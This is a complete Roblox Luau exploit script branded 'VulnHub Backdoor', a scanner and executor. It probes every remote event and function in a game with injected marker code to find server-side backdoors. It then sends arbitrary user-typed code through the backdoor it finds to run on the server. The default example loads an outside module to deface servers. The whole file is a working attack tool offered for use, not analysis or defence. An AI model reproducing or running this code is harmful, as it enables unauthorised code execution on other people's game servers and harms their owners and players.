local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local CoreGui = game:GetService("CoreGui")
local TweenService = game:GetService("TweenService")
local StarterGui = game:GetService("StarterGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local SoundService = game:GetService("SoundService")
local Lighting = game:GetService("Lighting")

local LocalPlayer = Players.LocalPlayer

local function getUiParent()
	local ok, res = pcall(function()
		return gethui and gethui() or CoreGui
	end)
	if ok and res then
		return res
	end
	if LocalPlayer then
		return LocalPlayer:WaitForChild("PlayerGui")
	end
	return CoreGui
end

local uiParent = getUiParent()
local existing = uiParent:FindFirstChild("GatewayGui")
if existing then
	existing:Destroy()
end

local G2L = {}

G2L["1"] = Instance.new("ScreenGui")
G2L["1"].Name = "GatewayGui"
G2L["1"].ResetOnSpawn = false
G2L["1"].IgnoreGuiInset = true
G2L["1"].DisplayOrder = 999999
G2L["1"].ZIndexBehavior = Enum.ZIndexBehavior.Sibling
G2L["1"].Parent = uiParent

G2L["2"] = Instance.new("Frame")
G2L["2"].Name = "Frame"
G2L["2"].AnchorPoint = Vector2.new(0.5, 0.5)
G2L["2"].Size = UDim2.new(0, 460, 0, 270)
G2L["2"].Position = UDim2.new(0.5, 0, 0.5, 0)
G2L["2"].BackgroundColor3 = Color3.fromRGB(18, 18, 22)
G2L["2"].BorderSizePixel = 0
G2L["2"].Parent = G2L["1"]

Instance.new("UICorner", G2L["2"]).CornerRadius = UDim.new(0, 10)
local mainStroke = Instance.new("UIStroke", G2L["2"])
mainStroke.Color = Color3.fromRGB(0, 180, 255)
mainStroke.Thickness = 1.5

local topBar = Instance.new("Frame")
topBar.Name = "TopBar"
topBar.Size = UDim2.new(1, 0, 0, 32)
topBar.BackgroundColor3 = Color3.fromRGB(26, 26, 32)
topBar.BorderSizePixel = 0
topBar.Parent = G2L["2"]
Instance.new("UICorner", topBar).CornerRadius = UDim.new(0, 10)

G2L["1d"] = Instance.new("TextLabel")
G2L["1d"].Name = "TitleLabel"
G2L["1d"].Size = UDim2.new(1, -44, 1, 0)
G2L["1d"].Position = UDim2.new(0, 12, 0, 0)
G2L["1d"].BackgroundTransparency = 1
G2L["1d"].Text = "VULNHUB BACKDOOR"
G2L["1d"].TextColor3 = Color3.fromRGB(0, 255, 200)
G2L["1d"].Font = Enum.Font.GothamBold
G2L["1d"].TextSize = 12
G2L["1d"].TextXAlignment = Enum.TextXAlignment.Left
G2L["1d"].Parent = topBar

local exitButton = Instance.new("TextButton")
exitButton.Name = "ExitButton"
exitButton.Size = UDim2.new(0, 24, 0, 24)
exitButton.Position = UDim2.new(1, -28, 0.5, -12)
exitButton.BackgroundColor3 = Color3.fromRGB(220, 60, 60)
exitButton.BorderSizePixel = 0
exitButton.Text = "×"
exitButton.TextColor3 = Color3.fromRGB(255, 255, 255)
exitButton.Font = Enum.Font.GothamBold
exitButton.TextSize = 15
exitButton.Parent = topBar
Instance.new("UICorner", exitButton).CornerRadius = UDim.new(0, 5)

local statusLabel = Instance.new("TextLabel")
statusLabel.Name = "StatusLabel"
statusLabel.Size = UDim2.new(1, -50, 0, 26)
statusLabel.Position = UDim2.new(0, 10, 0, 38)
statusLabel.BackgroundColor3 = Color3.fromRGB(32, 32, 40)
statusLabel.BorderSizePixel = 0
statusLabel.Text = "Remote scanner ready (Press LeftAlt to toggle UI)"
statusLabel.TextColor3 = Color3.fromRGB(235, 235, 240)
statusLabel.Font = Enum.Font.GothamBold
statusLabel.TextSize = 10
statusLabel.TextXAlignment = Enum.TextXAlignment.Left
statusLabel.TextWrapped = true
statusLabel.Parent = G2L["2"]
Instance.new("UICorner", statusLabel).CornerRadius = UDim.new(0, 6)

local statusIcon = Instance.new("TextLabel")
statusIcon.Name = "StatusIcon"
statusIcon.Size = UDim2.new(0, 24, 0, 24)
statusIcon.Position = UDim2.new(1, -34, 0, 39)
statusIcon.BackgroundTransparency = 1
statusIcon.Text = "🔍"
statusIcon.TextScaled = true
statusIcon.Visible = true
statusIcon.Parent = G2L["2"]

G2L["16"] = Instance.new("Frame")
G2L["16"].Name = "Scanner"
G2L["16"].Size = UDim2.new(1, -20, 0, 186)
G2L["16"].Position = UDim2.new(0, 10, 0, 72)
G2L["16"].BackgroundColor3 = Color3.fromRGB(24, 24, 30)
G2L["16"].BorderSizePixel = 0
G2L["16"].Visible = false
G2L["16"].Parent = G2L["2"]
Instance.new("UICorner", G2L["16"]).CornerRadius = UDim.new(0, 8)
local scannerStroke = Instance.new("UIStroke", G2L["16"])
scannerStroke.Color = Color3.fromRGB(0, 180, 255)
scannerStroke.Thickness = 1

local avatarLabel = Instance.new("ImageLabel")
avatarLabel.Name = "Avatar"
avatarLabel.AnchorPoint = Vector2.new(0.5, 0.5)
avatarLabel.Size = UDim2.new(0, 48, 0, 48)
avatarLabel.Position = UDim2.new(0.5, 0, 0, 36)
avatarLabel.BackgroundColor3 = Color3.fromRGB(28, 28, 36)
avatarLabel.BorderSizePixel = 0
avatarLabel.Image = ""
avatarLabel.Parent = G2L["16"]
Instance.new("UICorner", avatarLabel).CornerRadius = UDim.new(1, 0)
local avatarStroke = Instance.new("UIStroke", avatarLabel)
avatarStroke.Color = Color3.fromRGB(0, 180, 255)
avatarStroke.Thickness = 1.5

local subInfoLabel = Instance.new("TextLabel")
subInfoLabel.Name = "SubInfo"
subInfoLabel.Size = UDim2.new(1, -20, 0, 24)
subInfoLabel.Position = UDim2.new(0, 10, 0, 68)
subInfoLabel.BackgroundColor3 = Color3.fromRGB(28, 28, 36)
subInfoLabel.BorderSizePixel = 0
subInfoLabel.Text = LocalPlayer and ("Player: @" .. LocalPlayer.Name .. " (" .. LocalPlayer.DisplayName .. ")") or "Player: Unknown"
subInfoLabel.TextColor3 = Color3.fromRGB(0, 255, 200)
subInfoLabel.Font = Enum.Font.GothamBold
subInfoLabel.TextSize = 10
subInfoLabel.TextWrapped = true
subInfoLabel.Parent = G2L["16"]
Instance.new("UICorner", subInfoLabel).CornerRadius = UDim.new(0, 6)

G2L["1a"] = Instance.new("TextButton")
G2L["1a"].Name = "Button"
G2L["1a"].Size = UDim2.new(1, -20, 0, 38)
G2L["1a"].Position = UDim2.new(0, 10, 0, 104)
G2L["1a"].BackgroundColor3 = Color3.fromRGB(0, 160, 110)
G2L["1a"].BorderSizePixel = 0
G2L["1a"].Text = "Start Scan"
G2L["1a"].TextColor3 = Color3.fromRGB(255, 255, 255)
G2L["1a"].Font = Enum.Font.GothamBold
G2L["1a"].TextSize = 13
G2L["1a"].Parent = G2L["16"]
Instance.new("UICorner", G2L["1a"]).CornerRadius = UDim.new(0, 6)

local devFooterLabel = Instance.new("TextLabel")
devFooterLabel.Name = "DevFooter"
devFooterLabel.Size = UDim2.new(1, -20, 0, 24)
devFooterLabel.Position = UDim2.new(0, 10, 0, 150)
devFooterLabel.BackgroundColor3 = Color3.fromRGB(28, 28, 36)
devFooterLabel.BorderSizePixel = 0
devFooterLabel.Text = "VulnHub Backdoor | Scanner & Executor"
devFooterLabel.TextColor3 = Color3.fromRGB(0, 255, 200)
devFooterLabel.Font = Enum.Font.GothamBold
devFooterLabel.TextSize = 10
devFooterLabel.Parent = G2L["16"]
Instance.new("UICorner", devFooterLabel).CornerRadius = UDim.new(0, 6)

G2L["6"] = Instance.new("Folder")
G2L["6"].Name = "Executor"
G2L["6"].Parent = G2L["2"]

G2L["f"] = Instance.new("Frame")
G2L["f"].Name = "ExecutorBox"
G2L["f"].Size = UDim2.new(1, -20, 0, 142)
G2L["f"].Position = UDim2.new(0, 10, 0, 72)
G2L["f"].BackgroundColor3 = Color3.fromRGB(28, 28, 36)
G2L["f"].BorderSizePixel = 0
G2L["f"].Visible = false
G2L["f"].Parent = G2L["2"]
Instance.new("UICorner", G2L["f"]).CornerRadius = UDim.new(0, 8)
local boxStroke = Instance.new("UIStroke", G2L["f"])
boxStroke.Color = Color3.fromRGB(0, 180, 255)
boxStroke.Thickness = 1

local editorScroll = Instance.new("ScrollingFrame")
editorScroll.Name = "EditorScroll"
editorScroll.Size = UDim2.new(1, -12, 1, -10)
editorScroll.Position = UDim2.new(0, 6, 0, 5)
editorScroll.BackgroundTransparency = 1
editorScroll.BorderSizePixel = 0
editorScroll.ScrollBarThickness = 4
editorScroll.ScrollBarImageColor3 = Color3.fromRGB(0, 180, 255)
editorScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
editorScroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
editorScroll.Parent = G2L["f"]

local highlightLabel = Instance.new("TextLabel")
highlightLabel.Name = "SyntaxHighlight"
highlightLabel.Size = UDim2.new(1, -8, 0, 0)
highlightLabel.AutomaticSize = Enum.AutomaticSize.Y
highlightLabel.Position = UDim2.new(0, 0, 0, 0)
highlightLabel.BackgroundTransparency = 1
highlightLabel.RichText = true
highlightLabel.Text = ""
highlightLabel.TextColor3 = Color3.fromRGB(235, 235, 240)
highlightLabel.Font = Enum.Font.Code
highlightLabel.TextSize = 13
highlightLabel.TextXAlignment = Enum.TextXAlignment.Left
highlightLabel.TextYAlignment = Enum.TextYAlignment.Top
highlightLabel.TextWrapped = true
highlightLabel.ZIndex = 2
highlightLabel.Parent = editorScroll

G2L["11"] = Instance.new("TextBox")
G2L["11"].Name = "TextBox"
G2L["11"].Size = UDim2.new(1, -8, 1, 0)
G2L["11"].Position = UDim2.new(0, 0, 0, 0)
G2L["11"].BackgroundTransparency = 1
G2L["11"].Text = ""
G2L["11"].PlaceholderText = 'print("VulnHub Hub Loaded!")'
G2L["11"].PlaceholderColor3 = Color3.fromRGB(115, 122, 138)
G2L["11"].TextColor3 = Color3.fromRGB(235, 235, 240)
G2L["11"].TextTransparency = 1
G2L["11"].Font = Enum.Font.Code
G2L["11"].TextSize = 13
G2L["11"].TextXAlignment = Enum.TextXAlignment.Left
G2L["11"].TextYAlignment = Enum.TextYAlignment.Top
G2L["11"].TextWrapped = true
G2L["11"].MultiLine = true
G2L["11"].ClearTextOnFocus = false
G2L["11"].ZIndex = 3
G2L["11"].Parent = editorScroll

local EXAMPLE_CODE = 'require(79802892692544).load("c00lkid")'
local usingExample = true

local LUA_KEYWORDS = {
	["and"] = true, ["break"] = true, ["continue"] = true, ["do"] = true,
	["else"] = true, ["elseif"] = true, ["end"] = true, ["export"] = true,
	["false"] = true, ["for"] = true, ["function"] = true, ["if"] = true,
	["in"] = true, ["local"] = true, ["nil"] = true, ["not"] = true,
	["or"] = true, ["repeat"] = true, ["return"] = true, ["then"] = true,
	["true"] = true, ["type"] = true, ["typeof"] = true, ["until"] = true,
	["while"] = true,
}

local LUA_BUILTINS = {
	["game"] = true, ["workspace"] = true, ["script"] = true, ["shared"] = true,
	["task"] = true, ["coroutine"] = true, ["debug"] = true, ["math"] = true,
	["string"] = true, ["table"] = true, ["bit32"] = true, ["utf8"] = true,
	["os"] = true, ["buffer"] = true, ["vector"] = true, ["Instance"] = true,
	["Vector2"] = true, ["Vector3"] = true, ["CFrame"] = true, ["UDim"] = true,
	["UDim2"] = true, ["Color3"] = true, ["BrickColor"] = true, ["Enum"] = true,
	["TweenInfo"] = true, ["Ray"] = true, ["RaycastParams"] = true, ["NumberRange"] = true,
	["NumberSequence"] = true, ["ColorSequence"] = true, ["Rect"] = true, ["Region3"] = true,
	["print"] = true, ["warn"] = true, ["error"] = true, ["assert"] = true,
	["pcall"] = true, ["xpcall"] = true, ["pairs"] = true, ["ipairs"] = true,
	["next"] = true, ["select"] = true, ["unpack"] = true, ["tonumber"] = true,
	["tostring"] = true, ["setmetatable"] = true, ["getmetatable"] = true,
	["rawget"] = true, ["rawset"] = true, ["rawequal"] = true, ["rawlen"] = true,
	["require"] = true, ["delay"] = true, ["elapsedTime"] = true, ["gcinfo"] = true,
	["tick"] = true, ["time"] = true, ["wait"] = true, ["spawn"] = true,
	["getfenv"] = true, ["setfenv"] = true, ["newproxy"] = true,
}

local LUA_OPERATORS = {
	["+"] = true, ["-"] = true, ["*"] = true, ["/"] = true, ["//"] = true,
	["%"] = true, ["^"] = true, ["#"] = true, ["=="] = true, ["~="] = true,
	["<="] = true, [">="] = true, ["<"] = true, [">"] = true, ["="] = true,
	["+="] = true, ["-="] = true, ["*="] = true, ["/="] = true, ["//="] = true,
	["%="] = true, ["^="] = true, [".."] = true, ["..="] = true, ["..."] = true,
	["::"] = true, ["->"] = true,
}

local function escapeXml(text: string): string
	text = string.gsub(text, "&", "&amp;")
	text = string.gsub(text, "<", "&lt;")
	text = string.gsub(text, ">", "&gt;")
	text = string.gsub(text, "\"", "&quot;")
	return text
end

local function wrapColor(token: string, hex: string): string
	return '<font color="' .. hex .. '">' .. escapeXml(token) .. "</font>"
end

local function matchLongBracketClose(source: string, startPos: number, eqCount: number): number?
	local len = #source
	local i = startPos
	while i <= len - 1 - eqCount do
		if string.sub(source, i, i) == "]" then
			local eq = 0
			while i + 1 + eq <= len and string.sub(source, i + 1 + eq, i + 1 + eq) == "=" do
				eq += 1
			end
			if eq == eqCount and i + 1 + eq <= len and string.sub(source, i + 1 + eq, i + 1 + eq) == "]" then
				return i + 1 + eq
			end
		end
		i += 1
	end
	return nil
end

local function highlightLua(source: string): string
	local parts = {}
	local i, len = 1, #source

	while i <= len do
		local ch = string.sub(source, i, i)

		if string.sub(source, i, i + 1) == "--" then
			local afterDash = i + 2
			local eqMatch = string.match(string.sub(source, afterDash), "^%[(=*)%[")
			if eqMatch ~= nil then
				local eqCount = #eqMatch
				local openLen = 2 + eqCount
				local closePos = matchLongBracketClose(source, i + openLen, eqCount)
				local stop = closePos or len
				table.insert(parts, wrapColor(string.sub(source, i, stop), "#6A9955"))
				i = stop + 1
			else
				local nl = string.find(source, "\n", afterDash, true)
				local stop = nl and (nl - 1) or len
				table.insert(parts, wrapColor(string.sub(source, i, stop), "#6A9955"))
				i = stop + 1
			end
		elseif ch == "[" then
			local eqMatch = string.match(string.sub(source, i), "^%[(=*)%[")
			if eqMatch ~= nil then
				local eqCount = #eqMatch
				local closePos = matchLongBracketClose(source, i + 2 + eqCount, eqCount)
				local stop = closePos or len
				table.insert(parts, wrapColor(string.sub(source, i, stop), "#CE9178"))
				i = stop + 1
			else
				table.insert(parts, wrapColor(ch, "#D4D4D4"))
				i += 1
			end
		elseif ch == "`" then
			local j = i + 1
			while j <= len do
				local c = string.sub(source, j, j)
				if c == "\\" then
					j += 2
				elseif c == "`" then
					j += 1
					break
				else
					j += 1
				end
			end
			table.insert(parts, wrapColor(string.sub(source, i, j - 1), "#CE9178"))
			i = j
		elseif ch == '"' or ch == "'" then
			local quote = ch
			local j = i + 1
			local out = { quote }
			while j <= len do
				local c = string.sub(source, j, j)
				if c == "\\" then
					local escEnd = math.min(len, j + 1)
					table.insert(out, wrapColor(string.sub(source, j, escEnd), "#D7BA7D"))
					j = escEnd + 1
				elseif c == quote then
					table.insert(out, quote)
					j += 1
					break
				else
					table.insert(out, escapeXml(c))
					j += 1
				end
			end
			table.insert(parts, '<font color="#CE9178">' .. table.concat(out) .. "</font>")
			i = j
		elseif string.match(ch, "[%a_]") then
			local j = i + 1
			while j <= len and string.match(string.sub(source, j, j), "[%w_]") do
				j += 1
			end
			local word = string.sub(source, i, j - 1)

			local prevChar = (i > 1) and string.sub(source, i - 1, i - 1) or ""
			local k = j
			while k <= len and string.match(string.sub(source, k, k), "%s") do
				k += 1
			end
			local nextChar = (k <= len) and string.sub(source, k, k) or ""

			if LUA_KEYWORDS[word] then
				table.insert(parts, wrapColor(word, "#569CD6"))
			elseif prevChar == ":" and (nextChar == "(" or nextChar == '"' or nextChar == "'" or nextChar == "{") then
				table.insert(parts, wrapColor(word, "#DCDCAA"))
			elseif nextChar == "(" then
				if LUA_BUILTINS[word] then
					table.insert(parts, wrapColor(word, "#4EC9B0"))
				else
					table.insert(parts, wrapColor(word, "#DCDCAA"))
				end
			elseif LUA_BUILTINS[word] then
				table.insert(parts, wrapColor(word, "#4EC9B0"))
			elseif prevChar == "." then
				table.insert(parts, wrapColor(word, "#9CDCFE"))
			else
				table.insert(parts, wrapColor(word, "#E6EDF3"))
			end
			i = j
		elseif string.match(ch, "%d") or (ch == "." and i < len and string.match(string.sub(source, i + 1, i + 1), "%d")) then
			local j = i + 1
			if ch == "0" and i < len then
				local base = string.sub(source, i + 1, i + 1)
				if base == "x" or base == "X" then
					j = i + 2
					while j <= len and string.match(string.sub(source, j, j), "[%x_]") do
						j += 1
					end
				elseif base == "b" or base == "B" then
					j = i + 2
					while j <= len and string.match(string.sub(source, j, j), "[01_]") do
						j += 1
					end
				end
			end
			while j <= len and string.match(string.sub(source, j, j), "[%w_%.]") do
				local c = string.sub(source, j, j)
				if (c == "+" or c == "-") and j > 1 and string.match(string.sub(source, j - 1, j - 1), "[eEpP]") then
					j += 1
				elseif string.match(c, "[%w_%.]") then
					j += 1
				else
					break
				end
			end
			table.insert(parts, wrapColor(string.sub(source, i, j - 1), "#B5CEA8"))
			i = j
		else
			local matchedOp = nil
			for _, opLen in ipairs({ 3, 2, 1 }) do
				if i + opLen - 1 <= len then
					local candidate = string.sub(source, i, i + opLen - 1)
					if LUA_OPERATORS[candidate] then
						matchedOp = candidate
						break
					end
				end
			end

			if matchedOp then
				table.insert(parts, wrapColor(matchedOp, "#D4D4D4"))
				i += #matchedOp
			elseif ch == "(" or ch == ")" or ch == "[" or ch == "]" or ch == "{" or ch == "}" then
				table.insert(parts, wrapColor(ch, "#FFD700"))
				i += 1
			else
				table.insert(parts, escapeXml(ch))
				i += 1
			end
		end
	end

	return table.concat(parts)
end

local function syncSyntaxHighlight()
	if usingExample then
		highlightLabel.Text = '<font color="#737A8A">' .. escapeXml(EXAMPLE_CODE) .. "</font>"
	else
		highlightLabel.Text = highlightLua(G2L["11"].Text)
	end
	local minHeight = editorScroll.AbsoluteSize.Y
	local contentHeight = math.max(minHeight, highlightLabel.TextBounds.Y + 8)
	G2L["11"].Size = UDim2.new(1, -8, 0, contentHeight)
end

local function restoreExampleIfEmpty()
	if G2L["11"].Text == "" then
		usingExample = true
		syncSyntaxHighlight()
	end
end

G2L["11"].Focused:Connect(function()
	if usingExample then
		usingExample = false
		G2L["11"].Text = ""
		syncSyntaxHighlight()
	end
end)

G2L["11"].FocusLost:Connect(function()
	restoreExampleIfEmpty()
end)

G2L["11"]:GetPropertyChangedSignal("Text"):Connect(function()
	if G2L["11"].Text ~= "" then
		usingExample = false
	end
	syncSyntaxHighlight()
end)
editorScroll:GetPropertyChangedSignal("AbsoluteSize"):Connect(syncSyntaxHighlight)
restoreExampleIfEmpty()

G2L["7"] = Instance.new("Frame")
G2L["7"].Name = "Execute"
G2L["7"].Size = UDim2.new(0.62, -12, 0, 32)
G2L["7"].Position = UDim2.new(0, 10, 0, 222)
G2L["7"].BackgroundColor3 = Color3.fromRGB(0, 160, 110)
G2L["7"].BorderSizePixel = 0
G2L["7"].Visible = false
G2L["7"].Parent = G2L["2"]
Instance.new("UICorner", G2L["7"]).CornerRadius = UDim.new(0, 6)

G2L["8"] = Instance.new("TextButton")
G2L["8"].Name = "Button"
G2L["8"].Size = UDim2.new(1, 0, 1, 0)
G2L["8"].BackgroundTransparency = 1
G2L["8"].Text = "Execute"
G2L["8"].TextColor3 = Color3.fromRGB(255, 255, 255)
G2L["8"].Font = Enum.Font.GothamBold
G2L["8"].TextSize = 12
G2L["8"].Parent = G2L["7"]

G2L["b"] = Instance.new("Frame")
G2L["b"].Name = "Clear"
G2L["b"].Size = UDim2.new(0.38, -12, 0, 32)
G2L["b"].Position = UDim2.new(0.62, 2, 0, 222)
G2L["b"].BackgroundColor3 = Color3.fromRGB(32, 32, 40)
G2L["b"].BorderSizePixel = 0
G2L["b"].Visible = false
G2L["b"].Parent = G2L["2"]
Instance.new("UICorner", G2L["b"]).CornerRadius = UDim.new(0, 6)
local clearStroke = Instance.new("UIStroke", G2L["b"])
clearStroke.Color = Color3.fromRGB(0, 255, 200)
clearStroke.Thickness = 1

G2L["c"] = Instance.new("TextButton")
G2L["c"].Name = "Button"
G2L["c"].Size = UDim2.new(1, 0, 1, 0)
G2L["c"].BackgroundTransparency = 1
G2L["c"].Text = "Clear"
G2L["c"].TextColor3 = Color3.fromRGB(0, 255, 200)
G2L["c"].Font = Enum.Font.GothamBold
G2L["c"].TextSize = 12
G2L["c"].Parent = G2L["b"]

if LocalPlayer then
	pcall(function()
		local thumb = Players:GetUserThumbnailAsync(
			LocalPlayer.UserId,
			Enum.ThumbnailType.HeadShot,
			Enum.ThumbnailSize.Size150x150
		)
		if thumb then
			avatarLabel.Image = thumb
		end
	end)
end

local iconAnimating = false
local function setIconWiggle(iconText: string, animate: boolean)
	statusIcon.Text = iconText
	statusIcon.Visible = true
	statusIcon.Rotation = 0
	iconAnimating = animate
	if not animate then return end
	task.spawn(function()
		while iconAnimating and statusIcon and statusIcon.Parent and statusIcon.Visible do
			local t1 = TweenService:Create(statusIcon, TweenInfo.new(0.12, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), { Rotation = -14 })
			t1:Play()
			t1.Completed:Wait()
			if not iconAnimating or not statusIcon.Visible then break end
			local t2 = TweenService:Create(statusIcon, TweenInfo.new(0.12, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), { Rotation = 14 })
			t2:Play()
			t2.Completed:Wait()
		end
		if statusIcon and statusIcon.Parent then
			statusIcon.Rotation = 0
		end
	end)
end

exitButton.MouseButton1Click:Connect(function()
	iconAnimating = false
	if G2L["1"] then
		G2L["1"]:Destroy()
	end
end)

task.spawn(function()
	local GUI = G2L["2"]
	local alphabet = {
		"a","b","c","d","e","f","g","h","i","j","k","l","m","n","o","p","q","r","s","t","u","v","w","x","y","z",
		"A","B","C","D","E","F","G","H","I","J","K","L","M","N","O","P","Q","R","S","T","U","V","W","X","Y","Z",
	}

	local backdoor = nil
	local dynamicRemotes = {}
	local dynamicSeen = {}

	local function isRemoteInstance(inst: Instance): boolean
		return inst:IsA("RemoteEvent") or inst:IsA("RemoteFunction")
	end

	local function shouldSkipRemote(remote: Instance): boolean
		local fullName = remote:GetFullName()
		local topService = string.split(fullName, ".")[1]
		if topService == "RobloxReplicatedStorage" then
			return true
		end
		local parent = remote.Parent
		local p2 = parent and parent.Parent
		if parent == ReplicatedStorage or p2 == ReplicatedStorage then
			if remote:FindFirstChild("__FUNCTION") or remote.Name == "__FUNCTION" then
				return true
			end
			if parent and parent.Name == "DefaultChatSystemChatEvents" then
				return true
			end
		end
		return false
	end

	game.DescendantAdded:Connect(function(desc)
		if isRemoteInstance(desc) and not dynamicSeen[desc] and not shouldSkipRemote(desc) then
			dynamicSeen[desc] = true
			table.insert(dynamicRemotes, desc)
		end
	end)

	local function sendPayload(remote: Instance, ...)
		if not remote then return end
		local args = { ... }
		if remote:IsA("RemoteEvent") then
			pcall(function()
				remote:FireServer(table.unpack(args))
			end)
		elseif remote:IsA("RemoteFunction") then
			task.spawn(function()
				pcall(function()
					remote:InvokeServer(table.unpack(args))
				end)
			end)
		end
	end

	local function setExecutorVisible(state: boolean)
		G2L["16"].Visible = not state
		G2L["f"].Visible = state
		G2L["7"].Visible = state
		G2L["b"].Visible = state
	end

	local function notify(text)
		pcall(function()
			StarterGui:SetCore("SendNotification", {
				Title = "VulnHub Backdoor",
				Duration = 6,
				Text = tostring(text),
			})
		end)
	end

	setExecutorVisible(false)
	GUI.Visible = true

	local function generateName(length)
		local text = ""
		for _ = 1, length do
			text = text .. alphabet[math.random(1, #alphabet)]
		end
		return text
	end

	local function collectCandidateRemotes()
		local ordered, seen = {}, {}
		local priorityRoots = { ReplicatedStorage, workspace, SoundService, Lighting, Players }
		for _, root in ipairs(priorityRoots) do
			for _, desc in ipairs(root:GetDescendants()) do
				if isRemoteInstance(desc) and not seen[desc] and not shouldSkipRemote(desc) then
					seen[desc] = true
					table.insert(ordered, desc)
				end
			end
		end
		for _, desc in ipairs(dynamicRemotes) do
			if desc and desc.Parent and not seen[desc] and not shouldSkipRemote(desc) then
				seen[desc] = true
				table.insert(ordered, desc)
			end
		end
		return ordered
	end

	local function findRemote()
		local timee = os.clock()
		local remotes = {}
		local probesSent = 0

		local protectedName = "lh" .. tostring(game.PlaceId / 6666 * 1337 * game.PlaceId)
		local protected_backdoor = ReplicatedStorage:FindFirstChild(protectedName)
		if protected_backdoor and protected_backdoor:IsA("RemoteFunction") then
			local code = generateName(math.random(12, 30))
			local markerSnippet = "a=Instance.new('Model',workspace)a.Name='" .. code .. "'"
			task.spawn(function()
				pcall(function()
					protected_backdoor:InvokeServer("VulnHub Hub", markerSnippet)
				end)
			end)
			remotes[code] = protected_backdoor
		end

		local candidates = collectCandidateRemotes()
		statusLabel.Text = "Probing " .. tostring(#candidates) .. " remotes..."

		for _, remote in ipairs(candidates) do
			local markerCode
			repeat
				markerCode = generateName(math.random(12, 30))
			until not remotes[markerCode]

			local payload = "a=Instance.new('Model',workspace)a.Name='" .. markerCode .. "'"
			sendPayload(remote, payload)
			sendPayload(remote, "Run", payload)
			sendPayload(remote, { Code = payload })

			remotes[markerCode] = remote
			probesSent += 1
			if probesSent % 25 == 0 then
				task.wait(0.05)
			end
		end

		for _ = 1, 140 do
			for remoteCode, remote in pairs(remotes) do
				local foundModel = workspace:FindFirstChild(remoteCode)
				if foundModel then
					pcall(function() foundModel:Destroy() end)
					local elapsed = string.format("%.2f", os.clock() - timee)
					notify("Backdoor found! " .. elapsed .. "s")
					statusLabel.Text = "Backdoor found in " .. elapsed .. "s — Executor ready"
					statusLabel.TextColor3 = Color3.fromRGB(0, 255, 170)
					setIconWiggle("✅", false)
					backdoor = remote
					setExecutorVisible(true)
					return true
				end
			end
			task.wait(0.03)
		end

		return false
	end

	G2L["8"].MouseButton1Click:Connect(function()
		local rawText = G2L["11"].Text
		if usingExample or rawText == "" or string.match(rawText, "^%s*$") then
			notify("Enter a script first.")
			return
		end

		local playerName = LocalPlayer and LocalPlayer.Name or ""
		local scriptText = string.gsub(rawText, "%%username%%", playerName)
		local protectedName = "lh" .. tostring(game.PlaceId / 6666 * 1337 * game.PlaceId)
		local protected_backdoor = ReplicatedStorage:FindFirstChild(protectedName)

		if protected_backdoor and protected_backdoor:IsA("RemoteFunction") then
			task.spawn(function()
				pcall(function()
					protected_backdoor:InvokeServer("VulnHub Hub", scriptText)
				end)
			end)
			notify("Script executed successfully.")
		elseif backdoor then
			sendPayload(backdoor, scriptText)
			notify("Script executed successfully.")
		else
			notify("No active remote bound yet.")
			return
		end

		G2L["8"].Text = "Executed!"
		task.wait(0.5)
		G2L["8"].Text = "Execute"
	end)

	G2L["c"].MouseButton1Click:Connect(function()
		G2L["11"].Text = ""
		restoreExampleIfEmpty()
		G2L["c"].Text = "Cleared!"
		task.wait(0.5)
		G2L["c"].Text = "Clear"
	end)

	local searching = false
	G2L["1a"].MouseButton1Click:Connect(function()
		if searching then return end
		searching = true
		G2L["1a"].Text = "Scanning..."
		statusLabel.Text = "Scanning priority & dynamic remotes..."
		statusLabel.TextColor3 = Color3.fromRGB(235, 235, 240)
		setIconWiggle("⏳", true)

		if not findRemote() then
			G2L["1a"].Text = "Start Scan"
			statusLabel.Text = "No backdoor found in this game"
			statusLabel.TextColor3 = Color3.fromRGB(255, 90, 90)
			setIconWiggle("⚠️", true)
			searching = false
		end
	end)

	UserInputService.InputBegan:Connect(function(input, processed)
		if input.KeyCode == Enum.KeyCode.LeftAlt and not processed and GUI and GUI.Parent then
			GUI.Visible = not GUI.Visible
		end
	end)
end)

task.spawn(function()
	local frame = G2L["2"]
	local dragToggle, dragInput, dragStart, startPos = false, nil, nil, nil

	local function updateInput(input)
		local delta = input.Position - dragStart
		local targetPos = UDim2.new(
			startPos.X.Scale,
			startPos.X.Offset + delta.X,
			startPos.Y.Scale,
			startPos.Y.Offset + delta.Y
		)
		TweenService:Create(frame, TweenInfo.new(0.15), { Position = targetPos }):Play()
	end

	topBar.InputBegan:Connect(function(input)
		if (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch)
			and UserInputService:GetFocusedTextBox() == nil
		then
			dragToggle = true
			dragStart = input.Position
			startPos = frame.Position
			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then
					dragToggle = false
				end
			end)
		end
	end)

	topBar.InputChanged:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
			dragInput = input
		end
	end)

	UserInputService.InputChanged:Connect(function(input)
		if input == dragInput and dragToggle then
			updateInput(input)
		end
	end)
end)

return G2L["1"]
